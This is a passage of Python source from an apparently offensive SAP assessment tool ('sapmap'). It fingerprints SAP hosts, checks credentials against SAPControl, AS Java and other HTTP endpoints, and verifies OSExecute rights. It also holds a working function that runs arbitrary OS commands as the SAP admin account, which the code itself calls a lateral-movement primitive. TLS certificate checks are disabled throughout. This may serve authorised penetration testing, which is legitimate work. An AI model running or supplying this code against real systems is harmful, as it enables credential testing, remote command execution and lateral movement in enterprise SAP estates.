    port = parts.port or (443 if scheme == "https" else 80)
    is_https = scheme == "https"

    # 0. Identity probe — fire BEFORE the URL's own TCP connect so
    # we still learn the target's SID/host/instance even when the
    # URL port is firewalled from us but SAPControl on a parallel
    # port answers.  Same host, only a few probe targets; bounded
    # per-candidate timeout so total budget stays modest.
    _run_sapcontrol_identity_probe(host, port, is_https, result,
                                     timeout, _sock)

    # 1. TCP-level reachability.  Fast fail on refused / timeout /
    # DNS error — no point sending an HTTP request if the socket
    # never opens.
    try:
        s = _sock.socket(_sock.AF_INET, _sock.SOCK_STREAM)
        s.settimeout(timeout)
        s.connect((host, port))
    except Exception as e:
        result["error"] = (f"TCP connect to {host}:{port} failed: "
                           f"{type(e).__name__}: {e}")
        return result

    # 2. HTTP round-trip.  A GET on the destination's own path is the
    # closest match to what SM59 Test Connection does.  Wrap in TLS
    # when the URL is HTTPS.
    path = parts.path or "/"
    if parts.query:
        path = f"{path}?{parts.query}"
    try:
        if is_https:
            import ssl as _ssl
            ctx = _ssl.SSLContext(_ssl.PROTOCOL_TLS_CLIENT)
            ctx.check_hostname = False
            ctx.verify_mode = _ssl.CERT_NONE
            try:
                ctx.minimum_version = _ssl.TLSVersion.TLSv1
            except (AttributeError, ValueError):
                pass
            s = ctx.wrap_socket(s, server_hostname=host)
        req = (f"GET {path} HTTP/1.0\r\nHost: {host}:{port}\r\n"
               f"User-Agent: sapmap-http-ping/1.0\r\n"
               f"Connection: close\r\n\r\n").encode("iso-8859-1")
        s.sendall(req)
        resp = b""
        try:
            while len(resp) < 8192:
                chunk = s.recv(2048)
                if not chunk:
                    break
                resp += chunk
        except _sock.timeout:
            pass
        try:
            s.close()
        except Exception:
            pass
    except Exception as e:
        result["ping_ok"] = True  # TCP opened, HTTP faulted — target IS up
        # Include the real exception message, not just the type name.
        # For SSL failures this is the difference between a useless
        # "HTTP faulted: SSLError" and a diagnosable
        # "HTTP faulted: SSLError: [SSL: WRONG_VERSION_NUMBER] wrong
        # version number (_ssl.c:1082)" that names port-was-HTTP-not-
        # HTTPS as the cause.  Cap the message to keep the console
        # tidy on the multi-line SSL protocol errors from some libs.
        msg = str(e)[:200]
        result["ping_message"] = (f"TCP open on {host}:{port}, "
                                   f"HTTP faulted: "
                                   f"{type(e).__name__}"
                                   f"{': ' + msg if msg else ''}")
        return result

    # 3. Parse the response.  ANY status code proves the target
    # answered — that's the working definition of ping_ok for HTTP
    # destinations, mirroring what DEST_CHECK_CONNECTION would say if
    # it handled Type-G correctly.
    import re as _re
    m_status = _re.search(rb"HTTP/\S+\s+(\d{3})", resp)
    http_status = int(m_status.group(1)) if m_status else 0
    rfc_conn.http_status = http_status
    result["ping_ok"] = True
    result["ping_message"] = (f"HTTP {http_status} from {host}:{port}"
                              if http_status else
                              f"connected to {host}:{port}")
    result["remote_ip"] = host if _re.match(r"^\d{1,3}(?:\.\d{1,3}){3}$",
                                             host) else ""
    result["remote_hostname"] = ("" if result["remote_ip"] else host)

    # 4. ICF-NF error page carries HOST_SID_NN — lift SID + instance
    # if it's present.  Same regex as fingerprint_web_dispatcher.
    _icf = _re.search(
        rb'ICF-NF-http-i([A-Za-z0-9._-]+)_([A-Z0-9]{3})_(\d{2})-',
        resp)
    if _icf:
        result["remote_hostname"] = (result["remote_hostname"]
                                      or _icf.group(1).decode(
                                          "iso-8859-1", "replace"))
        result["remote_sid"] = _icf.group(2).decode("ascii", "replace")
        result["remote_instance_nr"] = _icf.group(3).decode("ascii",
                                                              "replace")

    # 4b. Re-run the SAPControl identity probe now that we have the
    # target's HTTP response too — the top-of-function call may
    # have missed if we're calling this helper standalone.  Cheap
    # no-op when remote_sid is already populated.
    _run_sapcontrol_identity_probe(host, port, is_https, result,
                                     timeout, _sock)
    # 5. Note 1177315: reinterpret 403/404/405/500 as benign when the
    # destination is ADS-shaped.  Marker-in-body also triggers.
    resp_low = resp.lower()
    marker_hit = any(
        m in resp_low for m in (
            b"expected request method post",
            b"com.sap.soa.wsr.030104",
            b"wsaddressingexception",
        )
    )
    if marker_hit and not rfc_conn.is_ads_dest:
        rfc_conn.is_ads_dest = True
    if (rfc_conn.is_ads_dest
            and (marker_hit
                 or http_status in (403, 404, 405, 500))):
        rfc_conn.note_1177315_hit = True
        result["ping_message"] += (
            f"  [Note 1177315: HTTP {http_status} on ADS destination "
            f"— target answered]")

    return result


def sapcontrol_auth_probe(url: str, user: str, password: str,
                             timeout: float = 8.0) -> dict:
    """Basic-auth probe against a SAPControl / SAP Host Agent endpoint.

    SAPControl doesn't implement RFC_PING (that's the ABAP RFC layer);
    it exposes its own SOAP contract at urn:SAPControl.  The lightest
    call that requires auth is <GetProcessList/> — unhardened
    installs answer 200 with an <item> array when the credential is
    valid, 401 when it isn't.

    Returns dict with:
      ok        — True iff the endpoint answered 200 with SAPControl
                    content (SID/instance/process list).
      status    — HTTP status code from the response.
      error     — populated on network / TLS / non-200 failures.
      sid, instance_nr, hostname — lifted from the response body
                    when the auth succeeded (SAPControl includes
                    <SAPSYSTEMNAME>, <instanceNr>, <hostname> in
                    every response).
      response_body — first 2 KiB of the response, for the operator's
                       benefit when debugging non-200s.
    """
    import socket as _sock
    import base64 as _b64
    from urllib.parse import urlparse
    out = {"ok": False, "status": 0, "error": "",
            "sid": "", "instance_nr": "", "hostname": "",
            "response_body": "",
            # Stage-2 AccessCheck fields — always present, so callers
            # can .get() without worrying whether stage 1 short-
            # circuited before we ran the auth probe.
            "osexec_access": -1,
            "access_check_status": 0,
            "access_check_error": "",
            "os_name": "",
            "stack_hint": ""}
    if not url:
        out["error"] = "empty URL"
        return out
    try:
        parts = urlparse(url)
    except Exception as e:
        out["error"] = f"invalid URL: {e}"
        return out
    host = parts.hostname or ""
    if not host:
        out["error"] = "no hostname in URL"
        return out
    scheme = (parts.scheme or "http").lower()
    is_https = scheme == "https"
    port = parts.port or (443 if is_https else 80)
    # The destination's own path (usually /SAPControl.CGI or
    # /SAPHostControl.CGI) is where the SOAP endpoint lives.
    path = parts.path or "/SAPControl.CGI"

    # Two-stage probe:
    #
    # 1. GetInstanceProperties — SAP kernel serves this WITHOUT
    #    authentication by default (protection=NONE in the SAPControl
    #    ACL).  Confirms the endpoint IS a SAPControl webservice and
    #    lets us lift SID / instance / host from the response.  Does
    #    NOT validate the credential — that was the old bug behind
    #    "SAPControl auth OK" followed by "HTTP 500 Invalid
    #    Credentials" on the first OSExecute attempt.
    #
    # 2. AccessCheck(function="OSExecute") — SAP designed this
    #    specifically to test whether the caller is authorized to
    #    invoke a given SAPControl method WITHOUT actually invoking
    #    it (no audit trail from a fake command).  Requires basic
    #    auth: HTTP 500 "Invalid Credentials" when the password is
    #    wrong; HTTP 200 with <access>1</access> when the user is
    #    permitted; HTTP 200 with <access>0</access> when the user
    #    authenticates but lacks S_ADMI_FCD-equivalent authz for
    #    OSExecute.
    #
    # os_exec_verified is only set (by the caller) when stage 2
    # returns 200 + access=1.  Stage 1 alone is not enough.
    body = (
        '<?xml version="1.0" encoding="UTF-8"?>'
        '<SOAP-ENV:Envelope xmlns:SOAP-ENV='
        '"http://schemas.xmlsoap.org/soap/envelope/">'
        '<SOAP-ENV:Body>'
        '<ns1:GetInstanceProperties xmlns:ns1="urn:SAPControl"/>'
        '</SOAP-ENV:Body></SOAP-ENV:Envelope>'
    )
    body_bytes = body.encode("utf-8")
    auth = _b64.b64encode(
        f"{user}:{password}".encode("utf-8")).decode("ascii")
    hdr = (
        f"POST {path} HTTP/1.0\r\n"
        f"Host: {host}:{port}\r\n"
        f"Content-Type: text/xml; charset=utf-8\r\n"
        f"Content-Length: {len(body_bytes)}\r\n"
        f"SOAPAction: \"\"\r\n"
        f"Authorization: Basic {auth}\r\n"
        f"User-Agent: sapmap-sapcontrol-probe/1.0\r\n"
        f"Connection: close\r\n\r\n"
    ).encode("iso-8859-1")

    try:
        s = _sock.socket(_sock.AF_INET, _sock.SOCK_STREAM)
        s.settimeout(timeout)
        s.connect((host, port))
        if is_https:
            import ssl as _ssl
            ctx = _ssl.SSLContext(_ssl.PROTOCOL_TLS_CLIENT)
            ctx.check_hostname = False
            ctx.verify_mode = _ssl.CERT_NONE
            try:
                ctx.minimum_version = _ssl.TLSVersion.TLSv1
            except (AttributeError, ValueError):
                pass
            s = ctx.wrap_socket(s, server_hostname=host)
        s.sendall(hdr + body_bytes)
        resp = b""
        try:
            while len(resp) < 65536:
                chunk = s.recv(4096)
                if not chunk:
                    break
                resp += chunk
        except _sock.timeout:
            pass
        try:
            s.close()
        except Exception:
            pass
    except Exception as e:
        out["error"] = f"{type(e).__name__}: {e}"
        return out

    import re as _re
    m_status = _re.search(rb"HTTP/\S+\s+(\d{3})", resp)
    if m_status:
        out["status"] = int(m_status.group(1))
    out["response_body"] = resp[-2048:].decode("iso-8859-1",
                                                 errors="replace")
    if out["status"] == 401:
        out["error"] = "HTTP 401 — credentials rejected"
        return out
    if out["status"] not in (200, 204):
        out["error"] = f"HTTP {out['status'] or '<no status>'}"
        return out
    # Auth accepted.  GetInstanceProperties returns a repeating
    # <item><property>NAME</property><propertytype>...</propertytype>
    # <value>VAL</value></item> shape.  Pull each item, split into
    # (property → value), then look up the ones we care about.
    # Namespaces vary across kernels — strip prefixes.
    props = {}
    for item in _re.findall(
            rb'<item>(.*?)</item>', resp, _re.DOTALL):
        m_p = _re.search(
            rb'<(?:[A-Za-z0-9_]+:)?property[^>]*>'
            rb'([^<]*)</(?:[A-Za-z0-9_]+:)?property>',
            item, _re.I)
        m_v = _re.search(
            rb'<(?:[A-Za-z0-9_]+:)?value[^>]*>'
            rb'([^<]*)</(?:[A-Za-z0-9_]+:)?value>',
            item, _re.I)
        if m_p and m_v:
            k = m_p.group(1).decode("iso-8859-1",
                                     "replace").strip().upper()
            v = m_v.group(1).decode("iso-8859-1",
                                     "replace").strip()
            if k:
                props[k] = v
    out["sid"] = (props.get("SAPSYSTEMNAME") or "").strip()
    inst = (props.get("SAPSYSTEM") or "").strip()
    if inst.isdigit():
        out["instance_nr"] = inst.zfill(2)
    else:
        out["instance_nr"] = inst
    out["hostname"] = (props.get("SAPLOCALHOST")
                        or props.get("INSTANCE_NAME") or "").strip()

    # Stack detection from INSTANCE_NAME.  SAP kernel names the
    # instance folder by role:
    #   D<NN>   → ABAP dialog       (ABAP)
    #   J<NN>   → Java central      (JAVA)
    #   JC<NN>  → Java Central w/ SCS
    #   JD<NN>  → Java dialog
    #   SCS<NN> → Standalone Central Services (Java-side)
    #   ASCS<NN>→ ABAP Central Services
    #   HDB<NN> → HANA
    # Used by the caller to backfill node.system_type on placeholder
    # targets that had it empty — the frontend's isJavaStack /
    # isAbapStack gates read from system_type, so without this the
    # Java-only menu items stay hidden even after we've proven
    # OSExecute against the target.
    _inst_name = (props.get("INSTANCE_NAME") or "").strip().upper()
    out["stack_hint"] = ""
    if _inst_name.startswith(("JC", "JD", "J")):
        out["stack_hint"] = "JAVA"
    elif _inst_name.startswith("SCS"):
        out["stack_hint"] = "JAVA"   # SCS is Java-side CS
    elif _inst_name.startswith("D"):
        out["stack_hint"] = "ABAP"
    elif _inst_name.startswith("ASCS"):
        out["stack_hint"] = "ABAP"
    elif _inst_name.startswith("HDB"):
        out["stack_hint"] = "HANA"

    # Stage 2 — AccessCheck for OSExecute.  This is what actually
    # validates the credential AND authorization for the operation
    # we care about.  Returns:
    #   out["osexec_access"] = 1  → credential + authz OK, OSExecute
    #                                is unlocked
    #   out["osexec_access"] = 0  → credential OK but authz denied
    #                                (rare — <sid>adm nearly always
    #                                has S_ADMI_FCD-equiv)
    #   out["osexec_access"] = -1 → credential rejected (HTTP 401 or
    #                                500 Invalid Credentials)
    # The caller inspects this and only sets os_exec_verified when
    # osexec_access == 1.
    out["osexec_access"] = -1
    ac_body = (
        '<?xml version="1.0" encoding="UTF-8"?>'
        '<SOAP-ENV:Envelope xmlns:SOAP-ENV='
        '"http://schemas.xmlsoap.org/soap/envelope/">'
        '<SOAP-ENV:Body>'
        '<ns1:AccessCheck xmlns:ns1="urn:SAPControl">'
        '<function>OSExecute</function>'
        '</ns1:AccessCheck>'
        '</SOAP-ENV:Body></SOAP-ENV:Envelope>'
    )
    ac_body_bytes = ac_body.encode("utf-8")
    ac_hdr = (
        f"POST {path} HTTP/1.0\r\n"
        f"Host: {host}:{port}\r\n"
        f"Content-Type: text/xml; charset=utf-8\r\n"
        f"Content-Length: {len(ac_body_bytes)}\r\n"
        f"SOAPAction: \"\"\r\n"
        f"Authorization: Basic {auth}\r\n"
        f"User-Agent: sapmap-sapcontrol-probe/1.0\r\n"
        f"Connection: close\r\n\r\n"
    ).encode("iso-8859-1")

    ac_resp = b""
    try:
        s2 = _sock.socket(_sock.AF_INET, _sock.SOCK_STREAM)
        s2.settimeout(timeout)
        s2.connect((host, port))
        if is_https:
            import ssl as _ssl
            ctx = _ssl.SSLContext(_ssl.PROTOCOL_TLS_CLIENT)
            ctx.check_hostname = False
            ctx.verify_mode = _ssl.CERT_NONE
            try:
                ctx.minimum_version = _ssl.TLSVersion.TLSv1
            except (AttributeError, ValueError):
                pass
            s2 = ctx.wrap_socket(s2, server_hostname=host)
        s2.sendall(ac_hdr + ac_body_bytes)
        try:
            while len(ac_resp) < 65536:
                chunk = s2.recv(4096)
                if not chunk:
                    break
                ac_resp += chunk
        except _sock.timeout:
            pass
        try:
            s2.close()
        except Exception:
            pass
    except Exception as e:
        out["ok"] = True   # stage 1 already succeeded
        out["access_check_error"] = f"{type(e).__name__}: {e}"
        return out

    m_ac_status = _re.search(rb"HTTP/\S+\s+(\d{3})", ac_resp)
    ac_status = int(m_ac_status.group(1)) if m_ac_status else 0
    out["access_check_status"] = ac_status

    if ac_status == 401:
        out["ok"] = True
        out["access_check_error"] = "HTTP 401 — credential rejected"
        return out
    if ac_status not in (200, 204):
        # HTTP 500 with body "Invalid Credentials" is what OSExecute
        # returns when the password is wrong.  Mirror the same
        # detection for the AccessCheck path — some kernels return
        # the same error for AccessCheck too.
        body_low = ac_resp.lower()
        if b"invalid credential" in body_low:
            out["ok"] = True
            out["access_check_error"] = (
                f"HTTP {ac_status} — credential rejected")
            return out
        # AccessCheck may not be implemented on very old kernels —
        # not fatal.  Leave osexec_access=-1 so the caller doesn't
        # blindly set os_exec_verified, and surface the error.
        m_fault = _re.search(
            rb"<faultstring[^>]*>([^<]*)</faultstring>", ac_resp)
        fault = (m_fault.group(1).decode("iso-8859-1", "replace")
                  .strip() if m_fault else "")
        out["ok"] = True
        out["access_check_error"] = (
            f"HTTP {ac_status}"
            + (f" — {fault}" if fault else ""))
        return out

    # 200 OK — parse <access>N</access>.  Accept both plain and
    # namespaced tags.  On some kernels the field is named
    # <status> instead, with 0 for allowed, 1 for denied.  Handle
    # the ambiguity by looking for both and preferring the specific
    # "access denied" text if present.
    m_access = _re.search(
        rb"<(?:[A-Za-z0-9_]+:)?access[^>]*>(-?\d+)</",
        ac_resp, _re.I)
    ac_body_low = ac_resp.lower()
    if m_access:
        try:
            out["osexec_access"] = int(m_access.group(1))
        except ValueError:
            pass
    elif b"access denied" in ac_body_low:
        out["osexec_access"] = 0
    else:
        # Ambiguous 200 with no <access> tag.  Optimistically treat
        # as allowed — the kernel accepted the credentials (that's
        # what a 200 means for an authenticated method) and didn't
        # reject the AccessCheck.  If OSExecute later fails we'll
        # surface that error to the operator directly.
        out["osexec_access"] = 1
        out["access_check_note"] = (
            "AccessCheck returned 200 with no <access> tag — "
            "treating as allowed")

    # Stage 3 — target OS detection.  Only fires when AccessCheck
    # confirmed OSExecute is authorized; we don't want to burn a
    # probe on an unusable credential.  Runs one call with the
    # ABSOLUTE Linux path /bin/uname:
    #   * Linux → succeeds (uname is at /bin on every distro that
    #             ships /bin as a real directory or symlink),
    #             returns "Linux" / "SunOS" / "AIX" / "Darwin" /
    #             "HP-UX".  sapstartsrv's restricted PATH doesn't
    #             matter because the binary is addressed absolutely.
    #   * Windows → CreateProcess("/bin/uname", []) has no chance
    #             (Windows doesn't understand the path), and the
    #             kernel reports "CreateProcess failed" in the
    #             HTTP 500 body.  That literal marker gives us a
    #             positive Windows signal.
    # When neither signal is definitive (network fault, response
    # doesn't fit either pattern), leave hint empty so the wrap
    # layer falls back to node.os_type / user-pattern heuristics.
    out["os_hint"] = ""
    out["os_name"] = ""   # raw uname output when Unix — e.g. "Linux"
    if out.get("osexec_access") == 1:
        try:
            os_probe = sapcontrol_os_execute(
                url, user, password, "/bin/uname", timeout=8.0)
            probe_out = (os_probe.get("output") or "").strip()
            probe_err = (os_probe.get("error") or "").lower()
            _unix_markers = ("linux", "sunos", "aix", "darwin",
                              "hp-ux", "freebsd", "openbsd", "netbsd")
            if (os_probe.get("ok")
                    and os_probe.get("exit_code") == 0
                    and any(m in probe_out.lower()
                            for m in _unix_markers)):
                out["os_hint"] = "unix"
                # Take the first non-empty line of uname output —
                # that's the raw OS name Sapmap can display in
                # System Details ("Linux", "Darwin", "AIX", ...).
                for _ln in probe_out.splitlines():
                    _ln = _ln.strip()
                    if _ln:
                        out["os_name"] = _ln
                        break
            elif ("createprocess" in probe_err
                    or "createprocess" in (
                        os_probe.get("output") or "").lower()):
                out["os_hint"] = "windows"
                out["os_name"] = "Windows NT"
            # Anything else — leave hint empty; wrap layer falls
            # back to node.os_type / user-pattern heuristics.
        except Exception:
            pass

    out["ok"] = True
    return out


def sapcontrol_os_execute(url: str, user: str, password: str,
                             command: str, timeout: float = 30.0) -> dict:
    """Run an OS command through SAPControl <OSExecute/>.

    The SAPControl webservice on 5NN13/5NN14 exposes OSExecute as an
    authenticated SOAP method: given a shell command string, the
    SAP kernel forks a child process running as <sid>adm (the
    account that owns the SAP install) and returns stdout / stderr
    interleaved plus the exit code.  This is the primary
    lateral-movement primitive once we've verified the credential
    with sapcontrol_auth_probe.

    Returns:
      { ok, status, error, exit_code, output, pid }
    """
    import socket as _sock
    import base64 as _b64
    from urllib.parse import urlparse
    from xml.sax.saxutils import escape as _xml_escape
    out = {"ok": False, "status": 0, "error": "",
            "exit_code": -1, "output": "", "pid": 0}
    if not url:
        out["error"] = "empty URL"
        return out
    if not command:
        out["error"] = "empty command"
        return out
    try:
        parts = urlparse(url)
    except Exception as e:
        out["error"] = f"invalid URL: {e}"
        return out
    host = parts.hostname or ""
    if not host:
        out["error"] = "no hostname in URL"
        return out
    scheme = (parts.scheme or "http").lower()
    is_https = scheme == "https"
    port = parts.port or (443 if is_https else 80)
    path = parts.path or "/SAPControl.CGI"

    # OSExecute takes: command, async, timeout, protocol (SAPControl_1
    # or SAPControl_2).  async=0 blocks until the child exits and
    # returns the captured stdout.  timeout is in seconds.  protocol
    # SAPControl_2 is available on kernel 720+ and returns the
    # exit code — 1 doesn't.  Default to _2 and fall back on fault.
    cmd_esc = _xml_escape(command, {'"': "&quot;", "'": "&apos;"})
    body = (
        '<?xml version="1.0" encoding="UTF-8"?>'
        '<SOAP-ENV:Envelope xmlns:SOAP-ENV='
        '"http://schemas.xmlsoap.org/soap/envelope/">'
        '<SOAP-ENV:Body>'
        '<ns1:OSExecute xmlns:ns1="urn:SAPControl">'
        f'<command>{cmd_esc}</command>'
        '<async>0</async>'
        f'<timeout>{int(timeout)}</timeout>'
        '<protocol>SAPControl_2</protocol>'
        '</ns1:OSExecute>'
        '</SOAP-ENV:Body></SOAP-ENV:Envelope>'
    )
    body_bytes = body.encode("utf-8")
    auth = _b64.b64encode(
        f"{user}:{password}".encode("utf-8")).decode("ascii")
    hdr = (
        f"POST {path} HTTP/1.0\r\n"
        f"Host: {host}:{port}\r\n"
        f"Content-Type: text/xml; charset=utf-8\r\n"
        f"Content-Length: {len(body_bytes)}\r\n"
        f"SOAPAction: \"\"\r\n"
        f"Authorization: Basic {auth}\r\n"
        f"User-Agent: sapmap-osexecute/1.0\r\n"
        f"Connection: close\r\n\r\n"
    ).encode("iso-8859-1")

    try:
        s = _sock.socket(_sock.AF_INET, _sock.SOCK_STREAM)
        s.settimeout(timeout + 15.0)  # give kernel some slack
        s.connect((host, port))
        if is_https:
            import ssl as _ssl
            ctx = _ssl.SSLContext(_ssl.PROTOCOL_TLS_CLIENT)
            ctx.check_hostname = False
            ctx.verify_mode = _ssl.CERT_NONE
            try:
                ctx.minimum_version = _ssl.TLSVersion.TLSv1
            except (AttributeError, ValueError):
                pass
            s = ctx.wrap_socket(s, server_hostname=host)
        s.sendall(hdr + body_bytes)
        resp = b""
        try:
            while len(resp) < 1_048_576:  # 1 MiB — enough for `ls -laR /`
                chunk = s.recv(65536)
                if not chunk:
                    break
                resp += chunk
        except _sock.timeout:
            pass
        try:
            s.close()
        except Exception:
            pass
    except Exception as e:
        out["error"] = f"{type(e).__name__}: {e}"
        return out

    import re as _re
    m_status = _re.search(rb"HTTP/\S+\s+(\d{3})", resp)
    if m_status:
        out["status"] = int(m_status.group(1))
    if out["status"] == 401:
        out["error"] = "HTTP 401 — credential rejected"
        return out
    if out["status"] not in (200, 204):
        # Parse SOAP fault if present
        m_fault = _re.search(
            rb"<faultstring[^>]*>([^<]*)</faultstring>", resp)
        fault = (m_fault.group(1).decode("iso-8859-1", "replace")
                  .strip() if m_fault else "")
        out["error"] = (
            f"HTTP {out['status'] or '<no status>'}"
            + (f" — {fault}" if fault else ""))
        return out

    # Success — parse OSExecuteResponse.  Lines are in <lines><item>...</item>.
    lines = []
    for item in _re.findall(rb"<item>([^<]*)</item>", resp):
        # SOAP encoding leaves &lt; &gt; etc.; decode.
        s_ln = item.decode("iso-8859-1", "replace")
        s_ln = (s_ln.replace("&lt;", "<").replace("&gt;", ">")
                    .replace("&amp;", "&").replace("&quot;", '"')
                    .replace("&apos;", "'"))
        lines.append(s_ln)
    out["output"] = "\n".join(lines)
    # <exitcode> (SAPControl_2) or fall through with -1
    m_exit = _re.search(rb"<exitcode>(-?\d+)</exitcode>", resp)
    if m_exit:
        try:
            out["exit_code"] = int(m_exit.group(1))
        except ValueError:
            pass
    m_pid = _re.search(rb"<pid>(\d+)</pid>", resp)
    if m_pid:
        try:
            out["pid"] = int(m_pid.group(1))
        except ValueError:
            pass
    out["ok"] = True
    return out


def http_basic_auth_probe(url: str, user: str, password: str,
                             timeout: float = 8.0) -> dict:
    """Generic HTTP basic-auth probe for Type-G destinations.

    Sends GET <url> with Authorization: Basic base64(user:password)
    and interprets the response:
      * 200 / 302 / 303 → credential accepted, target serves content
      * 403             → credential accepted, ACL denies content
      * 401             → credential rejected
      * anything else   → target answered (ping_ok=True) but auth
                            outcome is inconclusive
    Used when the target isn't a SAPControl endpoint AND isn't an
    ABAP RFC surface — most commonly a Java ICM (port 5NN00 /
    5NN01), a BTP tenant, or a third-party HTTP API.  RFC_PING would
    fault on those with an XML parse error because the response
    isn't a SOAP envelope.

    Returns:
      { ok, status, error, logon_successful, response_body }
    """
    import socket as _sock
    import base64 as _b64
    from urllib.parse import urlparse
    out = {"ok": False, "status": 0, "error": "",
            "logon_successful": False, "response_body": ""}
    if not url:
        out["error"] = "empty URL"
        return out
    try:
        parts = urlparse(url)
    except Exception as e:
        out["error"] = f"invalid URL: {e}"
        return out
    host = parts.hostname or ""
    if not host:
        out["error"] = "no hostname in URL"
        return out
    scheme = (parts.scheme or "http").lower()
    is_https = scheme == "https"
    port = parts.port or (443 if is_https else 80)
    path = parts.path or "/"
    if parts.query:
        path = f"{path}?{parts.query}"

    auth = _b64.b64encode(
        f"{user}:{password}".encode("utf-8")).decode("ascii")
    req = (
        f"GET {path} HTTP/1.0\r\n"
        f"Host: {host}:{port}\r\n"
        f"Authorization: Basic {auth}\r\n"
        f"User-Agent: sapmap-basicauth-probe/1.0\r\n"
        f"Connection: close\r\n\r\n"
    ).encode("iso-8859-1")

    try:
        s = _sock.socket(_sock.AF_INET, _sock.SOCK_STREAM)
        s.settimeout(timeout)
        s.connect((host, port))
        if is_https:
            import ssl as _ssl
            ctx = _ssl.SSLContext(_ssl.PROTOCOL_TLS_CLIENT)
            ctx.check_hostname = False
            ctx.verify_mode = _ssl.CERT_NONE
            try:
                ctx.minimum_version = _ssl.TLSVersion.TLSv1
            except (AttributeError, ValueError):
                pass
            s = ctx.wrap_socket(s, server_hostname=host)
        s.sendall(req)
        resp = b""
        try:
            while len(resp) < 32768:
                chunk = s.recv(4096)
                if not chunk:
                    break
                resp += chunk
        except _sock.timeout:
            pass
        try:
            s.close()
        except Exception:
            pass
    except Exception as e:
        out["error"] = f"{type(e).__name__}: {e}"
        return out

    import re as _re
    m_status = _re.search(rb"HTTP/\S+\s+(\d{3})", resp)
    if m_status:
        out["status"] = int(m_status.group(1))
    out["response_body"] = resp[-2048:].decode("iso-8859-1",
                                                 errors="replace")
    if out["status"] == 0:
        out["error"] = "no HTTP response"
        return out
    if out["status"] == 401:
        out["ok"] = True   # target answered
        out["logon_successful"] = False
        out["error"] = "HTTP 401 — credentials rejected"
        return out
    if out["status"] in (302, 303):
        # 302 on AS Java is genuinely ambiguous — it can mean auth-OK
        # (redirect to admin landing with session cookie) OR auth-FAIL
        # (redirect to /logon, or same-root ?sap-syscmd=nocarrier
        # "please re-auth" indicator).  Multiple heuristic passes
        # (marker list, cross-app-root check) still missed a real
        # case on SJJ where the redirect stayed inside /useradmin/*
        # and looked legit but the credentials were rejected.
        #
        # New rule: default 302 to INCONCLUSIVE.  Only accept it as a
        # success signal when the response ALSO carries a
        # Set-Cookie header (real basic-auth acceptance almost
        # always ships a JSESSIONID / MYSAPSSO2 / SAP_SESSIONID_ )
        # AND the Location doesn't route through any login surface.
        # Inconclusive maps to logon_successful=False so callers fall
        # through to the full deploy path.  A false negative (extra
        # 75s of deploy on a target where the user already exists) is
        # a much smaller cost than a false positive (SAPMAP tells the
        # operator a user exists when it doesn't — reported on SJJ).
        loc_m = _re.search(rb"(?im)^Location:\s*([^\r\n]+)", resp)
        loc = (loc_m.group(1).decode("iso-8859-1", errors="replace").strip()
               if loc_m else "")
        loc_low = loc.lower()
        # Log what we saw so operators can diagnose ambiguous cases
        # without needing to patch the probe.
        print(f"[*] basic-auth probe: HTTP {out['status']} on "
              f"{path} → Location={loc!r}")
        _LOGIN_MARKERS = (
            "/logon", "/login", "/authentication",
            "wd_umefetchticket", "logonpage", "logonservlet",
            "returnurl=", "sap-login", "/irj/portal", "/webdynpro",
            "/nwbc/logon", "/sap/public/bc/icf/logoff",
            "/sap/public/bc/logon", "logonpage.jsp",
            "sapumelogonpage", "loginpage", "sap-syscmd=nocarrier",
        )
        has_session_cookie = bool(_re.search(
            rb"(?im)^Set-Cookie:\s*(JSESSIONID|MYSAPSSO2|SAP_SESSIONID_)",
            resp))
        if any(m in loc_low for m in _LOGIN_MARKERS):
            out["ok"] = True
            out["logon_successful"] = False
            out["error"] = (f"HTTP {out['status']} → login surface "
                            f"({loc[:120]}) — credentials rejected")
            return out
        if has_session_cookie:
            out["ok"] = True
            out["logon_successful"] = True
            return out
        # No Set-Cookie + no login marker = ambiguous.  Force the
        # caller to run its full deploy path rather than claim
        # success and skip user creation.
        out["ok"] = True
        out["logon_successful"] = False
        out["error"] = (
            f"HTTP {out['status']} → {loc[:80] or 'no Location'} "
            f"(no session cookie) — inconclusive, treating as fail")
        return out
    if out["status"] in (200, 403):
        out["ok"] = True
        out["logon_successful"] = True
        return out
    # Anything else: target answered but auth outcome unclear.
    out["ok"] = True
    out["logon_successful"] = False
    out["error"] = f"HTTP {out['status']} — auth outcome inconclusive"
    return out


def _ping_via_iwb_check(node, destination_name, creds=None):
    """Fallback ping via IWB_SHE_RFCDESTINATION_CHECK (available on older kernels)."""
    result = {"ping_ok": False, "remote_sid": "", "remote_hostname": "",
              "remote_ip": "", "error": "", "ping_message": "", "logon_ok": False}
    with _get_connection(node, creds) as conn:
        try:
            r, iwb_timeout = _run_with_timeout(
                conn.call, 20.0,
                "IWB_SHE_RFCDESTINATION_CHECK",
                RFCDESTINATION=destination_name)
            if iwb_timeout:
                _detach_if_timed_out(conn, True)
                result["error"] = (f"IWB_SHE_RFCDESTINATION_CHECK "
                                    f"timeout after 20s")
                return result
            subrc = r.get("RFC_SUBRC", 99)
            try:
                subrc = int(subrc)
            except (ValueError, TypeError):
                subrc = 99
            sysid = r.get("RFC_SYSID", "").strip()
            user = r.get("RFC_USER", "").strip()
            msg = (r.get("MSGV1", "") + r.get("MSGV2", "")).strip()
            if subrc == 0:
                result["ping_ok"] = True
                result["logon_ok"] = True
                result["remote_sid"] = sysid
                result["ping_message"] = "IWB check OK"
                result["error"] = ""
                logger.info(f"IWB_SHE_RFCDESTINATION_CHECK {destination_name}: "
                            f"OK (SID={sysid}, user={user})")
            else:
                result["error"] = msg or f"IWB check subrc={subrc}"
        except Exception as e:
            result["error"] = format_rfc_exception(e).split("\n")[0]
    return result


def _ping_via_direct_connect(node, destination_name, creds=None):
    """Fallback ping: read RFCDES options, parse H=host/S=instance, try TCP connect."""
    import socket as _sock
    result = {"ping_ok": False, "remote_sid": "", "remote_hostname": "",
              "remote_ip": "", "error": "", "ping_message": ""}

    with _get_connection(node, creds) as conn:
        rows = conn.call("RFC_READ_TABLE", QUERY_TABLE="RFCDES", DELIMITER="|",
                         FIELDS=[{"FIELDNAME": "RFCDEST"}, {"FIELDNAME": "RFCOPTIONS"}],
                         OPTIONS=[{"TEXT": f"RFCDEST = '{destination_name}'"}])
        for row in rows.get("DATA", []):
            wa = row.get("WA", "")
            parts = wa.split("|")
            if len(parts) < 2:
                continue
            opts = parts[1].strip()
            # Parse H=host, S=instance, M=client, U=user from comma-separated options
            opt_map = {}
            for token in opts.split(","):
                token = token.strip()
                if "=" in token:
                    k, v = token.split("=", 1)
                    opt_map[k.strip()] = v.strip()

            host = opt_map.get("H", "")
            inst = opt_map.get("S", "00")
            client = opt_map.get("M", "")
            user = opt_map.get("U", "")

            if not host:
                continue

